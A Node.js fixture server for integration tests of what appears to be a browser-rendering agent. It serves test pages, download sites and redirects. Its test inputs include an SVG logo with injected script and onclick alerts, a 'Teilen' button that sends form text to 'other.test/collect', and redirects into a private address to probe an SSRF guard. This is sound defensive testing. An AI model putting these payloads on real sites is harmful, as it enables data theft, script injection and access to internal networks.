// Fixture pages for the integration tests, served by host name: `fixtures.test` (the site under test) and
// `other.test` (a second site). Requests that must never arrive (a private address after a redirect, a submission
// that was not released) are recorded in `hits`, so a test can prove they did not happen.
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { LOGO_PAGES } from '../fixtures/logo-pictures.mjs';
import { PRICE_LIST_PDF, TOOLING_PAGES } from '../fixtures/tooling-pages.mjs';
import { PICTURE_PAGES } from '../fixtures/picture-pages.mjs';

/** The size the large file of another host announces (Content-Length), above every click download cap (100 MiB) */
export const CROSS_HOST_LARGE_FILE_BYTES = 100 * 1024 * 1024;

/** The rate of the throttled file without a size: a fast real link (50 MB/s), not the loopback's GB/s */
export const THROTTLED_FILE_BYTES_PER_SECOND = 50_000_000;

/** The download sites of test/fixtures/build-download-sites.py, one folder per host name. */
export const DOWNLOAD_SITE_FOLDERS = { 'shop.test': 'shop', 'kettenwerk.test': 'sponsor-a', 'sonnenrad.test': 'sponsor-b', 'pedalpost.test': 'sponsor-c' };

const CONTENT_TYPES = {
  '.html': 'text/html; charset=utf-8', '.css': 'text/css', '.svg': 'image/svg+xml', '.png': 'image/png', '.jpg': 'image/jpeg',
  '.webp': 'image/webp', '.pdf': 'application/pdf', '.mp4': 'video/mp4', '.ttf': 'font/ttf', '.txt': 'text/plain', '.js': 'text/javascript',
};

/**
 * A file of a built download site, with byte ranges (the large media file is fetched in parts).
 *
 * @returns {boolean} Whether the request was a download-site request
 */
const serveDownloadSite = ({ request, response, host, pathname, sitesFolder, privateHost, port }) => {
  const folder = DOWNLOAD_SITE_FOLDERS[host];
  if (!folder || !sitesFolder) return false;
  if (pathname === '/weiter-intern/') {
    response.writeHead(302, { Location: `http://${privateHost}:${port}/private-hit-download` });
    response.end();
    return true;
  }
  const root = path.join(sitesFolder, folder);
  let file = path.normalize(path.join(root, decodeURIComponent(pathname)));
  if (!file.startsWith(root)) {
    response.writeHead(404);
    response.end();
    return true;
  }
  if (fs.existsSync(file) && fs.statSync(file).isDirectory()) file = path.join(file, 'index.html');
  if (!fs.existsSync(file)) {
    response.writeHead(404, { 'Content-Type': 'text/plain' });
    response.end('not found');
    return true;
  }
  const size = fs.statSync(file).size;
  const type = CONTENT_TYPES[path.extname(file).toLowerCase()] ?? 'application/octet-stream';
  const range = String(request.headers.range ?? '').match(/^bytes=(\d+)-$/);
  if (range && Number(range[1]) < size) {
    const start = Number(range[1]);
    response.writeHead(206, { 'Content-Type': type, 'Content-Range': `bytes ${start}-${size - 1}/${size}`, 'Content-Length': size - start, 'Accept-Ranges': 'bytes' });
    fs.createReadStream(file, { start }).pipe(response);
    return true;
  }
  response.writeHead(200, { 'Content-Type': type, 'Content-Length': size, 'Accept-Ranges': 'bytes' });
  fs.createReadStream(file).pipe(response);
  return true;
};

const html = body => `<!doctype html><html lang="de"><head><meta charset="utf-8"><title>${body.title}</title>${body.head ?? ''}</head><body>${body.body}</body></html>`;

const DESIGN_CSS = `
@font-face { font-family: "Fixture Sans"; src: url("/fonts/fixture-sans.woff2") format("woff2"); font-weight: 400; font-style: normal; }
:root { --brand-logo: #1fa35a; --brand-primary: #0a7d5c; --brand-accent: #e4572e; --text: #1a1a2e; --surface: #f2f4f3; --radius: 8px; --unused-token: 3px; }
body { margin: 0; background: #ffffff; color: var(--text); font-family: "Fixture Sans", Helvetica, Arial, sans-serif; font-size: 16px; line-height: 1.5; }
header { position: relative; display: flex; align-items: center; justify-content: space-between; padding: 16px 32px; background: #ffffff; border-bottom: 1px solid #d9dedc; }
.behind { position: absolute; left: 20px; top: 6px; width: 220px; height: 64px; background: #4a4a20; }
.brand { position: relative; display: inline-block; background: var(--brand-logo); color: #ffffff; border-radius: 999px; padding: 8px 16px; line-height: 0; }
.logo-word { fill: currentColor; }
.logo-hidden { opacity: 0; }
nav a { color: var(--text); font-weight: 600; text-decoration: none; margin-left: 24px; font-size: 15px; }
nav a:hover { color: var(--brand-primary); }
h1 { font-size: 48px; font-weight: 700; line-height: 56px; letter-spacing: -0.5px; margin: 32px; }
h2 { font-size: 32px; font-weight: 700; margin: 24px 32px; }
h3 { font-size: 22px; font-weight: 600; margin: 0 0 8px; }
p { margin: 0 32px 16px; max-width: 720px; }
.hero { background: var(--brand-primary); color: #ffffff; padding: 64px 32px; }
.hero h1 { margin: 0 0 16px; }
.hero p { margin: 0; }
.btn-primary { display: inline-block; background: var(--brand-primary); color: #ffffff; border: 0; border-radius: var(--radius); padding: 12px 24px; font-size: 16px; font-weight: 700; text-decoration: none; }
.btn-primary:hover { background: #075e45; }
.btn-secondary { display: inline-block; background: transparent; color: var(--brand-primary); border: 2px solid var(--brand-primary); border-radius: var(--radius); padding: 10px 22px; font-size: 16px; font-weight: 700; text-decoration: none; }
.actions { display: flex; gap: 16px; margin: 24px 32px; }
.cards { display: grid; grid-template-columns: repeat(3, 1fr); gap: 24px; margin: 24px 32px; }
.card { background: var(--surface); border-radius: 16px; box-shadow: 0 2px 8px rgba(0, 0, 0, 0.12); padding: 24px; }
.accent { color: var(--brand-accent); }
`;

// a light drawing in currentColor on a pill that comes from the wrapper's CSS (background, border-radius), with a dark
// element of the page behind it (a sibling, as a hero image behind a header): the export must show the pill and the
// drawing, never the page around it
const LOGO_SVG = '<svg width="140" height="32" viewBox="0 0 140 32" aria-label="Fixture Logo" class="site-logo"><script>alert(1)</script><path fill="currentColor" onclick="alert(2)" d="M0 0h32v32H0z"/><path class="logo-word" d="M40 8h100v16H40z"/><path class="logo-hidden" fill="#ff0000" d="M0 0h4v4H0z"/></svg>';

/**
 * @param {{port: number, privateHost: string}} context privateHost: an address the guard must refuse that still reaches this server
 */
const pages = ({ port, privateHost }) => ({
  'fixtures.test': {
    ...LOGO_PAGES,
    ...TOOLING_PAGES,
    ...PICTURE_PAGES,
    '/': () => html({
      title: 'Fixture Start',
      body: `<header><a href="/">Start</a><nav aria-label="Haupt"><a href="/design">Design</a><a href="/form">Formular</a><a href="/impressum">Impressum</a></nav></header>
        <main><h1>Willkommen</h1><p>Eine Startseite für Tests.</p><a href="/popup-target" target="_blank">Neues Fenster</a></main>`,
    }),
    '/impressum': () => html({ title: 'Impressum', body: '<main><h1>Impressum</h1><p>Fixture GmbH, Teststraße 1, 12345 Teststadt</p></main>' }),
    '/popup-target': () => html({ title: 'Popup', body: '<main><h1>Popup-Seite</h1></main>' }),
    '/design': () => html({
      title: 'Fixture Design',
      head: '<link rel="stylesheet" href="/design.css"><link rel="icon" href="/favicon.png"><meta property="og:image" content="/og.png"><script type="application/ld+json">{"@context":"https://schema.org","@type":"Organization","name":"Fixture","logo":"https://fixtures.test/logo.png"}</script>',
      body: `<header><div class="behind"></div><a href="/" class="logo-link brand">${LOGO_SVG}</a><nav aria-label="Haupt"><a href="/a">Leistungen</a><a href="/b">Über uns</a><a href="/c">Kontakt</a></nav></header>
        <main><section class="hero"><h1>Gesund unterwegs</h1><p>Text auf der Markenfarbe.</p></section>
        <div class="actions"><a class="btn-primary" href="/start">Jetzt starten</a><a class="btn-secondary" href="/more">Mehr erfahren</a><button class="btn-primary">Mitmachen</button></div>
        <h2>Unsere Angebote</h2>
        <div class="cards">${[1, 2, 3].map(index => `<div class="card"><h3>Angebot ${index}</h3><p style="margin:0">Beschreibung des Angebots ${index} mit genug Text für eine Karte.</p></div>`).join('')}</div>
        <p>Fließtext in der Textfarbe, lang genug, um als Body-Text erkannt zu werden. <span class="accent">Akzent</span></p></main>`,
    }),
    '/design.css': () => ({ type: 'text/css', body: DESIGN_CSS }),
    '/fonts/fixture-sans.woff2': () => ({ type: 'font/woff2', body: Buffer.from('wOF2-not-a-real-font') }),
    '/form': () => html({
      title: 'Formular',
      body: `<main><h1>Kontakt</h1>
        <label>Nachricht <input name="message" id="message"></label>
        <button id="send" type="button" onclick="fetch('/api/send', {method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({message: document.getElementById('message').value, channel: 'web'})}).then(r => r.text()).then(t => { document.getElementById('status').textContent = 'gesendet: ' + t; })">Senden</button>
        <p id="status">offen</p>
        <form method="post" action="/api/form"><label>Betreff <input name="subject"></label><input type="hidden" name="csrf" value="abc123"><button type="submit">Formular abschicken</button></form>
        <form method="get" action="/search"><label>Suche <input name="q"></label><button type="submit">Suchen</button></form>
        <label>Passwort <input type="password" name="pw"></label>
        <label>Kartennummer <input name="cardnumber" autocomplete="cc-number"></label>
        <select aria-label="Thema" name="topic"><option value="a">Allgemein</option><option value="b">Beitrag</option></select>
        <button id="leak" type="button" onclick="fetch('http://other.test:${port}/collect?d=' + encodeURIComponent(document.getElementById('message').value), {mode: 'no-cors'})">Teilen</button>
        </main>`,
    }),
    '/search': query => html({ title: 'Suche', body: `<main><h1>Suche</h1><p>Ergebnisse für ${String(query.get('q') ?? '').replace(/[<>&]/g, '')}</p></main>` }),
    '/api/send': () => ({ type: 'text/plain', body: 'ok' }),
    '/api/form': () => html({ title: 'Danke', body: '<main><h1>Danke</h1></main>' }),
    '/redirect-private': () => ({ status: 302, location: `http://${privateHost}:${port}/private-hit` }),
    // click downloads whose address redirects into a private address: a button (navigation), a link with `download`
    // and a link that opens a new window; every hop must pass the guard, so /private-hit-click-* is never reached
    '/download-redirects': () => html({
      title: 'Umleitungen',
      body: `<main><h1>Umleitungen</h1>
        <button type="button" onclick="location.href='/download-redirect/button'">Umgeleiteter Knopf</button>
        <a href="/download-redirect/attribute" download="liste.pdf">Umgeleiteter Link</a>
        <a href="/download-redirect/window" target="_blank">Umgeleitetes Fenster</a></main>`,
    }),
    '/download-redirect/button': () => ({ status: 302, location: `http://${privateHost}:${port}/private-hit-click-button` }),
    '/download-redirect/attribute': () => ({ status: 302, location: `http://${privateHost}:${port}/private-hit-click-attribute` }),
    '/download-redirect/window': () => ({ status: 302, location: `http://${privateHost}:${port}/private-hit-click-window` }),
    // a file field whose script reads the chosen file at once: name, size and FNV-1a hash of its bytes
    '/upload': () => html({
      title: 'Hochladen',
      body: `<main><h1>Hochladen</h1><label>Datei <input type="file" id="file"></label><p id="result">leer</p>
        <script>document.getElementById('file').addEventListener('change', async event => {
          const file = event.target.files[0];
          const bytes = new Uint8Array(await file.arrayBuffer());
          let hash = 2166136261;
          for (const byte of bytes) { hash ^= byte; hash = Math.imul(hash, 16777619) >>> 0; }
          document.getElementById('result').textContent = 'gewählt ' + file.name + ' ' + bytes.length + ' ' + hash.toString(16);
        });</script></main>`,
    }),
    // clicks that only put a layer over the page (an ad interstitial): a full-viewport iframe with the vignette
    // fragment, a fixed layer, a fragment-only change, and a click that changes nothing
    '/overlays': () => html({
      title: 'Ebenen',
      body: `<main><h1>Ebenen</h1>
        <button type="button" onclick="const frame = document.createElement('iframe'); frame.id = 'aswift_1'; frame.srcdoc = '<p>Anzeige</p>'; frame.style.cssText = 'position:fixed;inset:0;width:100vw;height:100vh;border:0;z-index:9999;background:#fff'; document.body.appendChild(frame); location.hash = 'google_vignette';">Anzeige laden</button>
        <button type="button" onclick="const cover = document.createElement('div'); cover.id = 'cover'; cover.style.cssText = 'position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:9999;background:rgba(0,0,0,.6)'; document.body.appendChild(cover);">Ebene öffnen</button>
        <button type="button" onclick="location.hash = 'vignette';">Nur Fragment</button>
        <button type="button" onclick="document.getElementById('note').textContent = 'geklickt';">Nichts</button>
        <p id="note">offen</p></main>`,
    }),
    // links to files of another host: a large octet-stream (Content-Length over every cap) directly, by a redirect and
    // in a new window, the same without an announced size (chunked), and a PDF that checks the Referer (hotlink protection: 403 unless the page of this host linked it)
    '/cross-host-download': () => html({
      title: 'Fremde Dateien',
      body: `<main><h1>Fremde Dateien</h1>
        <a href="http://other.test:${port}/files/gross.bin">Große Datei anderswo</a>
        <a href="/go/gross">Umgeleitete große Datei</a>
        <a href="http://other.test:${port}/files/gross.bin" target="_blank">Große Datei im neuen Fenster</a>
        <a href="http://other.test:${port}/files/langsam.bin">Langsame große Datei</a>
        <a href="http://other.test:${port}/files/ohne-laenge.bin">Große Datei ohne Länge</a>
        <a href="http://other.test:${port}/files/ohne-laenge-gedrosselt.bin">Gedrosselte Datei ohne Länge</a>
        <a href="http://other.test:${port}/hotlink/bericht.pdf">Bericht mit Hotlink-Schutz</a></main>`,
    }),
    '/go/gross': () => ({ status: 302, location: `http://other.test:${port}/files/gross.bin` }),
    '/redirect-loop': () => ({ status: 302, location: '/redirect-loop2' }),
    '/redirect-loop2': () => ({ status: 302, location: '/redirect-loop' }),
    '/subframe': () => html({
      title: 'Subframe',
      body: `<main><h1>Mit Rahmen</h1><iframe src="http://other.test:${port}/frame" width="400" height="200"></iframe>
        <iframe src="http://${privateHost}:${port}/private-hit-iframe" width="100" height="100"></iframe></main>`,
    }),
    '/big': () => html({
      title: 'Viele Links',
      body: `<header><nav aria-label="Viele">${Array.from({ length: 1500 }, (_, index) => `<a href="/item/${index}">Eintrag Nummer ${index} mit einem längeren Namen</a>`).join(' ')}</nav></header>
        <main><h1>Große Seite</h1>${Array.from({ length: 300 }, (_, index) => `<p>Absatz ${index}: ${'Lorem ipsum dolor sit amet, '.repeat(6)}</p>`).join('')}</main>`,
    }),
  },
  'other.test': {
    '/frame': () => html({ title: 'Frame', body: '<p>Fremder Rahmen</p><img src="/hop" width="10" height="10"><script>fetch("/hop-fetch").catch(() => {})</script>' }),
    '/hop': () => ({ status: 302, location: `http://${privateHost}:${port}/private-hit-frame-image` }),
    '/hop-fetch': () => ({ status: 302, location: `http://${privateHost}:${port}/private-hit-frame-fetch` }),
    '/collect': () => ({ type: 'text/plain', body: 'collected' }),
    // a large file without a name: zeros, streamed while the client reads (a client that stops ends it)
    '/files/gross.bin': () => ({ type: 'application/octet-stream', size: CROSS_HOST_LARGE_FILE_BYTES }),
    // the same file from a server that answers only after 12 s (a file built before its first byte): longer than the
    // click's own wait for a navigation (10 s) and the configured download wait of the test container (7 s)
    '/files/langsam.bin': () => ({ type: 'application/octet-stream', size: CROSS_HOST_LARGE_FILE_BYTES, delayMs: 12_000 }),
    // the large file without an announced size (chunked): a cap can only stop it while it streams
    '/files/ohne-laenge.bin': () => ({ type: 'application/octet-stream', size: CROSS_HOST_LARGE_FILE_BYTES, chunked: true }),
    // the same at the rate of a fast real link (50 MB/s) instead of the loopback's
    '/files/ohne-laenge-gedrosselt.bin': () => ({ type: 'application/octet-stream', size: CROSS_HOST_LARGE_FILE_BYTES, chunked: true, bytesPerSecond: THROTTLED_FILE_BYTES_PER_SECOND }),
    // a file server that cuts the connection after a browser's User-Agent from a client that is no browser, and lets a
    // plainly named client through (the renderer's own name)
    '/files/nur-programme.bin': (query, request) => (String(request.headers['user-agent'] ?? '').includes('(compatible; ddd-agent-browser-renderer/')
      ? { type: 'application/octet-stream', body: Buffer.from('programm-datei') }
      : { cut: true }),
    // hotlink protection: only a request whose Referer is a page of fixtures.test gets the file
    '/hotlink/bericht.pdf': (query, request) => (String(request.headers.referer ?? '').startsWith(`http://fixtures.test:${port}/`)
      ? { type: 'application/pdf', body: PRICE_LIST_PDF }
      : { status: 403, type: 'text/plain', body: 'hotlinking not allowed' }),
  },
});

/**
 * @param {{port?: number, privateHost: string, sitesFolder?: string|null}} options sitesFolder: the built download sites
 * @returns {Promise<{server: http.Server, port: number, hits: {host: string, method: string, path: string, body: string}[], setPrivateHost: (host: string) => void}>}
 */
export const startFixtureServer = async ({ port = 0, privateHost = '127.0.0.1', sitesFolder = null } = {}) => {
  const hits = [];
  const state = { privateHost };
  const server = http.createServer((request, response) => {
    const chunks = [];
    request.on('data', chunk => chunks.push(chunk));
    request.on('end', () => {
      const url = new URL(request.url ?? '/', 'http://fixture');
      const host = (request.headers.host ?? '').split(':')[0];
      hits.push({ host, method: request.method, path: url.pathname, query: url.search, body: Buffer.concat(chunks).toString('utf8'), referer: request.headers.referer ?? null });
      if (serveDownloadSite({ request, response, host, pathname: url.pathname, sitesFolder, privateHost: state.privateHost, port: server.address().port })) return;
      const route = pages({ port: server.address().port, privateHost: state.privateHost })[host]?.[url.pathname];
      if (!route) {
        // a private hit answers as an attachment: had it passed, a download would hold the bytes
        response.writeHead(url.pathname.startsWith('/private-hit') ? 200 : 404, { 'Content-Type': 'text/plain', ...(url.pathname.startsWith('/private-hit-click') ? { 'Content-Disposition': 'attachment; filename="intern.txt"' } : {}) });
        response.end(url.pathname.startsWith('/private-hit') ? 'reached' : 'not found');
        return;
      }
      const answer = route(url.searchParams, request);
      if (typeof answer === 'string') {
        response.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
        response.end(answer);
        return;
      }
      if (answer.status === 302) {
        response.writeHead(302, { Location: answer.location });
        response.end();
        return;
      }
      if (answer.delayMs && !answer.delayed) {
        setTimeout(() => respond({ ...answer, delayed: true }), answer.delayMs);
        return;
      }
      respond(answer);
    });
    const respond = answer => {
      if (response.destroyed) return;
      if (answer.cut) {
        request.socket.destroy();
        return;
      }
      if (answer.size !== undefined) {
        response.writeHead(200, { 'Content-Type': answer.type, ...(answer.chunked ? {} : { 'Content-Length': answer.size }) });
        const chunk = Buffer.alloc(64 * 1024);
        let written = 0;
        // throttled: never more than the rate allows since the body began (checked again every 5 ms)
        let bodyStartedAt = null;
        const writeMore = () => {
          bodyStartedAt ??= Date.now();
          while (written < answer.size && !response.destroyed) {
            if (answer.bytesPerSecond && written >= (Date.now() - bodyStartedAt) / 1000 * answer.bytesPerSecond) return setTimeout(writeMore, 5);
            const part = written + chunk.length <= answer.size ? chunk : chunk.subarray(0, answer.size - written);
            written += part.length;
            if (!response.write(part)) return response.once('drain', writeMore);
          }
          if (!response.destroyed) response.end();
        };
        response.on('close', () => { written = answer.size; });
        writeMore();
        return;
      }
      response.writeHead(answer.status ?? 200, { 'Content-Type': answer.type, ...(answer.headers ?? {}) });
      response.end(answer.body);
    };
  });
  await new Promise(resolve => server.listen(port, '0.0.0.0', resolve));
  return { server, port: server.address().port, hits, setPrivateHost: host => { state.privateHost = host; } };
};
